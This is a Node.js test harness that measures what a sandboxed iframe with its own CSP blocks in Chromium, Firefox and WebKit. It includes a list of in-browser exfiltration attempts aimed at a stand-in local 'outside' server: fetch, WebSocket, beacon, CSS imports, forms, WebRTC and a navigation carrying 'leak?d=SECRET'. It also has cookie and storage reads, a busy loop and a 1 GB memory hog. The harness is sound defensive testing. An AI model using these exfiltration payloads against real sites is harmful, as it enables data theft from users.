// What a sandboxed iframe with its own strict CSP really blocks, and whether a loop inside it freezes the page.
// Usage: node iframe-probe.mjs <chromium|firefox|webkit> …   (see README.md)
// The "app" is http://127.0.0.1, the outside world is http://localhost (another site). Everything the outside
// server or the UDP port receives is a leak; a browser's own "it threw" is never taken as proof.
import http from "node:http";
import dgram from "node:dgram";
import { BROWSERS } from "./browsers.mjs";

const sleep = (ms) => new Promise((done) => setTimeout(done, ms));
const leaks = [];
const apiCalls = [];
const udp = dgram.createSocket("udp4");
udp.on("message", () => leaks.push("udp (WebRTC STUN)"));
await new Promise((done) => udp.bind(0, "127.0.0.1", done));

const outside = http.createServer((request, response) => {
  leaks.push(request.url);
  response.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/plain" });
  response.end("outside");
});
outside.on("upgrade", (request, socket) => { leaks.push(`websocket ${request.url}`); socket.destroy(); });
await new Promise((done) => outside.listen(0, "127.0.0.1", done));
const OUT = `http://localhost:${outside.address().port}`;

const FRAME_CSP = "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval' blob:; worker-src blob:; style-src 'unsafe-inline'; img-src data:; base-uri 'none'; form-action 'none'; webrtc 'block'; sandbox allow-scripts";
// The frame page: trusted code only; the program arrives by postMessage and runs in the page or in a worker.
const FRAME = `<!doctype html><meta charset="utf-8"><body><script>
addEventListener("message", (event) => {
  const { code, inWorker } = event.data;
  if (inWorker) {
    const worker = new Worker(URL.createObjectURL(new Blob([code], { type: "text/javascript" })));
    worker.onmessage = (m) => parent.postMessage(m.data, "*");
    worker.onerror = (e) => parent.postMessage({ report: { worker: "error " + e.message } }, "*");
  } else new Function(code)();
});
parent.postMessage({ ready: true }, "*");
</script>`;

let appCsp = null;
let frameOrigin = "";
const app = http.createServer((request, response) => {
  const path = new URL(request.url, "http://x").pathname;
  if (path === "/api/me") {
    apiCalls.push(request.headers.cookie ?? "(no cookie)");
    response.writeHead(200).end("me");
  } else if (path === "/frame.html") {
    response.writeHead(200, { "content-type": "text/html", "content-security-policy": FRAME_CSP });
    response.end(FRAME);
  } else {
    const headers = { "content-type": "text/html", "set-cookie": "session=SECRET; SameSite=Lax" };
    if (appCsp) headers["content-security-policy"] = appCsp;
    response.writeHead(200, headers);
    response.end(`<!doctype html><meta charset="utf-8"><title>app</title><body><p id="secret">SECRET-DOM</p><script>
localStorage.setItem("k", "SECRET-LS"); sessionStorage.setItem("k", "SECRET-SS"); indexedDB.open("app-db", 1);
window.messages = [];
window.start = (code, { inWorker = false, origin = "" } = {}) => {
  document.querySelector("iframe")?.remove();
  window.messages = [];
  const frame = document.createElement("iframe");
  frame.setAttribute("sandbox", "allow-scripts");
  frame.setAttribute("allow", "");
  frame.src = origin + "/frame.html";
  onmessage = (event) => {
    if (event.source !== frame.contentWindow) return;
    if (event.data.ready) frame.contentWindow.postMessage({ code, inWorker }, "*");
    else window.messages.push(event.data);
  };
  document.body.append(frame);
};
let last = performance.now(); window.maxGap = 0; window.ticks = 0;
setInterval(() => { const now = performance.now(); window.maxGap = Math.max(window.maxGap, now - last); last = now; window.ticks += 1; }, 50);
</script>`);
  }
});
await new Promise((done) => app.listen(0, "127.0.0.1", done));
const APP = `http://127.0.0.1:${app.address().port}`;

// The attacks, as the program would write them. Each records what the program itself observed.
const ATTACKS = `
const report = {};
const attempt = async (name, fn) => {
  try { report[name] = String(await Promise.race([fn(), new Promise((r) => setTimeout(() => r("no answer"), 800))])).slice(0, 60); }
  catch (error) { report[name] = "threw " + error.name; }
};
(async () => {
  await attempt("cookie", () => document.cookie || "empty");
  await attempt("localStorage", () => localStorage.getItem("k"));
  await attempt("sessionStorage", () => sessionStorage.getItem("k"));
  await attempt("indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("app-db"); r.onsuccess = () => ok("OPENED " + [...r.result.objectStoreNames]); r.onerror = () => no(r.error); }));
  await attempt("caches", () => caches.keys().then((k) => "keys " + k));
  await attempt("store anything", () => { localStorage.setItem("x", "1"); return "STORED"; });
  await attempt("parent DOM", () => parent.document.getElementById("secret").textContent);
  await attempt("top DOM", () => top.document.title);
  await attempt("service worker", () => navigator.serviceWorker.register("/sw.js").then(() => "REGISTERED"));
  await attempt("api with sign-in", () => fetch("__APP__/api/me", { credentials: "include", mode: "no-cors" }).then(() => "SENT"));
  await attempt("fetch", () => fetch("__OUT__/fetch", { mode: "no-cors" }).then(() => "SENT"));
  await attempt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", "__OUT__/xhr", false); x.send(); return "SENT"; });
  await attempt("websocket", () => { new WebSocket("__OUT__/ws".replace("http", "ws")); return "created"; });
  await attempt("eventsource", () => { new EventSource("__OUT__/sse"); return "created"; });
  await attempt("beacon", () => navigator.sendBeacon("__OUT__/beacon", "x"));
  await attempt("image", () => { new Image().src = "__OUT__/img"; return "set"; });
  await attempt("css", () => { const s = document.createElement("style"); s.textContent = "@import url(__OUT__/import.css); body{background:url(__OUT__/bg.png)} @font-face{font-family:f;src:url(__OUT__/font.woff)} body{font-family:f}"; document.head.append(s); return "added"; });
  await attempt("link hints", () => { for (const rel of ["prefetch", "preload", "preconnect", "dns-prefetch", "stylesheet", "modulepreload", "prerender"]) { const l = document.createElement("link"); l.rel = rel; l.as = "script"; l.href = "__OUT__/link-" + rel; document.head.append(l); } return "added"; });
  await attempt("script/video/iframe src", () => { for (const [tag, at] of [["script", "script"], ["video", "video"], ["iframe", "iframe"], ["object", "object"]]) { const e = document.createElement(tag); e[tag === "object" ? "data" : "src"] = "__OUT__/" + at; document.body.append(e); } return "added"; });
  await attempt("form", () => { const f = document.createElement("form"); f.action = "__OUT__/form"; document.body.append(f); f.submit(); return "submitted"; });
  await attempt("webrtc", async () => { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:__UDP__" }] }); pc.createDataChannel("d"); await pc.setLocalDescription(await pc.createOffer()); await new Promise((r) => setTimeout(r, 600)); return "created"; });
  await attempt("top navigation", () => { top.location.href = "__OUT__/top"; return "assigned"; });
  await attempt("window.open", () => window.open("__OUT__/popup") ? "OPENED" : "null");
  await attempt("dialog", () => { alert("x"); return "returned"; });
  await attempt("clipboard", () => navigator.clipboard.writeText("x").then(() => "WROTE"));
  await attempt("camera", () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => "GOT"));
  await attempt("full screen", () => document.documentElement.requestFullscreen().then(() => "FULL"));
  await attempt("download", () => { const a = document.createElement("a"); a.href = "data:text/plain,x"; a.download = "x.txt"; document.body.append(a); a.click(); return "clicked"; });
  parent.postMessage({ report }, "*");
})();`;

const WORKER_ATTACKS = `
const report = {};
const attempt = async (name, fn) => {
  try { report[name] = String(await Promise.race([fn(), new Promise((r) => setTimeout(() => r("no answer"), 800))])).slice(0, 60); }
  catch (error) { report[name] = "threw " + error.name; }
};
(async () => {
  await attempt("dom", () => typeof document);
  await attempt("indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("app-db"); r.onsuccess = () => ok("OPENED " + [...r.result.objectStoreNames]); r.onerror = () => no(r.error); }));
  await attempt("api with sign-in", () => fetch("__APP__/api/me", { credentials: "include", mode: "no-cors" }).then(() => "SENT"));
  await attempt("fetch", () => fetch("__OUT__/worker-fetch", { mode: "no-cors" }).then(() => "SENT"));
  await attempt("websocket", () => { new WebSocket("__OUT__/worker-ws".replace("http", "ws")); return "created"; });
  await attempt("importScripts", () => { importScripts("__OUT__/worker-import"); return "LOADED"; });
  postMessage({ report });
})();`;

const fill = (code) => code.replaceAll("__APP__", APP).replaceAll("__OUT__", OUT).replaceAll("__UDP__", String(udp.address().port));
const BUSY = "const end = Date.now() + 4000; while (Date.now() < end);";
// Allocates up to 1 GB of real (written) memory and says how far it got: is there any ceiling of its own?
const HOG = "const keep = []; let mb = 0; try { while (mb < 1024) { keep.push(new Uint8Array(32 * 1048576).fill(1)); mb += 32; } postMessage({ mb }); } catch (e) { postMessage({ mb, stopped: e.name }); }";

async function waitFor(browser, expression, ms = 20_000) {
  for (const end = Date.now() + ms; Date.now() < end;) {
    const value = await browser.run(expression);
    if (value) return value;
    await sleep(100);
  }
  return null;
}

async function measure(name) {
  const browser = await BROWSERS[name]();
  const out = { version: browser.version };
  try {
    for (const inWorker of [false, true]) {
      const key = inWorker ? "worker in frame" : "frame";
      leaks.length = 0; apiCalls.length = 0; appCsp = null;
      await browser.goto(APP + "/");
      await browser.run(`window.start(${JSON.stringify(fill(inWorker ? WORKER_ATTACKS : ATTACKS))}, { inWorker: ${inWorker} })`);
      const report = await waitFor(browser, "window.messages.find((m) => m.report)?.report");
      await sleep(1500);
      out[key] = { saw: report, outsideReceived: [...new Set(leaks)], apiCallsWithCookie: apiCalls.filter((c) => c.includes("SECRET")).length, apiCalls: apiCalls.length, newWindows: await browser.windows(), stillApp: await browser.run("document.title === 'app'") };
    }
    // The frame moves ITSELF to an outside address, carrying data in it. Only the app page's frame-src can stop it.
    for (const [key, csp] of [["self navigation, app CSP report-only (today)", null], ["self navigation, app frame-src 'self' enforced", "frame-src 'self'"], ["self navigation, meta refresh, frame-src 'self'", "frame-src 'self'"]]) {
      leaks.length = 0; appCsp = csp;
      await browser.goto(APP + "/");
      const code = key.includes("meta")
        ? `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${OUT}/leak?d=SECRET"; document.head.append(m);`
        : `location.href = "${OUT}/leak?d=SECRET";`;
      await browser.run(`window.start(${JSON.stringify(code)})`);
      await sleep(1500);
      out[key] = [...new Set(leaks)];
    }
    appCsp = null;
    // Freeze: how long the app page's own 50 ms timer stopped while the program kept a thread busy for 4 s.
    for (const [key, code, options] of [
      ["busy loop, frame same host", BUSY, {}],
      ["busy loop, frame other host", BUSY, { origin: APP.replace("127.0.0.1", "localhost") }],
      ["busy loop, worker in frame", BUSY, { inWorker: true }],
    ]) {
      await browser.goto(APP + "/");
      await sleep(500);
      await browser.run(`(window.maxGap = 0, window.start(${JSON.stringify(code)}, ${JSON.stringify(options)}))`);
      await sleep(5500);
      out[key] = `page stopped ${Math.round(await browser.run("window.maxGap"))} ms`;
    }
    await browser.goto(APP + "/");
    await browser.run(`window.start(${JSON.stringify(HOG)}, { inWorker: true })`);
    out["memory, worker in frame"] = await waitFor(browser, "window.messages.find((m) => 'mb' in m)", 60_000);
  } catch (error) {
    out.error = error.message;
  } finally {
    await browser.close();
  }
  return out;
}

for (const name of process.argv.slice(2)) console.log(JSON.stringify({ [name]: await measure(name) }, null, 1));
udp.close(); app.close(); outside.close();
process.exit(0);
